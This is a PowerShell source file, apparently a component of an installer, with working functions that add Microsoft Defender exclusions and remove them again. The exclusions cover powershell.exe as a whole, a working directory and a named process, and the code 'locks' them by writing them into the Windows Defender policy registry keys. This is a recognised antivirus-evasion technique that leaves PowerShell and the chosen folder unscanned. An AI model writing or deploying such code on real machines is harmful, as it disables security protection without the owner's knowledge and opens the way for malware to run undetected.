if (-not (Get-Command Write-Log -ErrorAction SilentlyContinue)) {
    function Write-Log {
        param([string]$Message, [string]$Level = 'INFO')
        Write-Host "[$Level] $Message"
    }
}

function Get-DefenderPolicyKeys {
    @{
        Paths      = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths'
        Processes  = 'HKLM:\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Processes'
    }
}

function Test-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    try {
        return (@((Get-Item -LiteralPath $Key -ErrorAction Stop).Property) -contains $Name)
    } catch {
        return $false
    }
}

function Add-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return $false }
    if (-not (Test-Path -LiteralPath $Key)) {
        Write-Log "Creating registry key: $Key"
        New-Item -Path $Key -Force -ErrorAction Stop | Out-Null
    }
    if (Test-DefenderPolicyValue -Key $Key -Name $Name) { 
        Write-Log "Registry value already exists: $Name in $Key"
        return $false 
    }
    Write-Log "Adding registry value: $Name in $Key"
    New-ItemProperty -Path $Key -Name $Name -Value 0 -PropertyType DWORD -Force -ErrorAction Stop | Out-Null
    return $true
}

function Remove-DefenderPolicyValue {
    param([string]$Key, [string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return $false }
    if (-not (Test-Path -LiteralPath $Key)) { return $false }
    if (-not (Test-DefenderPolicyValue -Key $Key -Name $Name)) { return $false }
    Write-Log "Removing registry value: $Name from $Key"
    Remove-ItemProperty -LiteralPath $Key -Name $Name -Force -ErrorAction Stop | Out-Null
    return $true
}

function Set-DefenderExclusions {
    Write-Log "=== Setting Defender exclusions ==="
    
    $basePath = $Global:CURRENT_DIR
    $processName = "$($Global:CURRENT_NAME).exe"
    $psProcess = "powershell.exe"
    
    Write-Log "Target path: $basePath"
    Write-Log "Target process: $processName"
    Write-Log "PowerShell process: $psProcess"
    
    if (-not (Test-Path $basePath)) {
        Write-Log "Base path does not exist, creating: $basePath"
        New-Item -ItemType Directory -Path $basePath -Force | Out-Null
    }
    
    $keys = Get-DefenderPolicyKeys
    
    try {
        if (Get-Command Add-MpPreference -ErrorAction SilentlyContinue) {
            Write-Log "Applying PowerShell exclusion first..."
            Add-MpPreference -ExclusionProcess $psProcess -ErrorAction Stop
            Write-Log "PowerShell exclusion applied"
            
            Write-Log "Applying path exclusion: $basePath"
            Add-MpPreference -ExclusionPath $basePath -ErrorAction Stop
            Write-Log "Path exclusion applied"
            
            Write-Log "Applying process exclusion: $processName"
            Add-MpPreference -ExclusionProcess $processName -ErrorAction Stop
            Write-Log "Process exclusion applied"
        } else {
            Write-Log "Add-MpPreference not available" "WARN"
        }
    } catch {
        Write-Log "Failed to apply exclusions via Add-MpPreference: $($_.Exception.Message)" "ERROR"
    }
    
    try {
        Write-Log "Locking PowerShell exclusion in registry..."
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name $psProcess) {
            Write-Log "PowerShell exclusion locked"
        }
        
        Write-Log "Locking path exclusion in registry..."
        if (Add-DefenderPolicyValue -Key $keys.Paths -Name $basePath) {
            Write-Log "Path exclusion locked"
        }
        
        Write-Log "Locking process exclusion in registry..."
        if (Add-DefenderPolicyValue -Key $keys.Processes -Name $processName) {
            Write-Log "Process exclusion locked"
        }
    } catch {
        Write-Log "Failed to lock exclusions in registry: $($_.Exception.Message)" "ERROR"
    }
    
    Write-Log "=== Defender exclusions setup complete ==="
}

function Remove-DefenderExclusions {
    param([string]$Path, [string]$Process)
    
    Write-Log "=== Removing Defender exclusions ==="
    
    $keys = Get-DefenderPolicyKeys
    
    if (Get-Command Remove-MpPreference -ErrorAction SilentlyContinue) {
        if ($Path) { 
            Remove-MpPreference -ExclusionPath $Path -ErrorAction SilentlyContinue 
        }
        if ($Process) { 
            Remove-MpPreference -ExclusionProcess $Process -ErrorAction SilentlyContinue 
        }
        Remove-MpPreference -ExclusionProcess "powershell.exe" -ErrorAction SilentlyContinue
    }
    
    if ($Path) {
        try {
            Remove-DefenderPolicyValue -Key $keys.Paths -Name $Path | Out-Null
        } catch {}
    }
    
    if ($Process) {
        try {
            Remove-DefenderPolicyValue -Key $keys.Processes -Name $Process | Out-Null
        } catch {}
    }
    
    Remove-DefenderPolicyValue -Key $keys.Processes -Name "powershell.exe" | Out-Null
    
    Write-Log "=== Defender exclusions removal complete ==="
}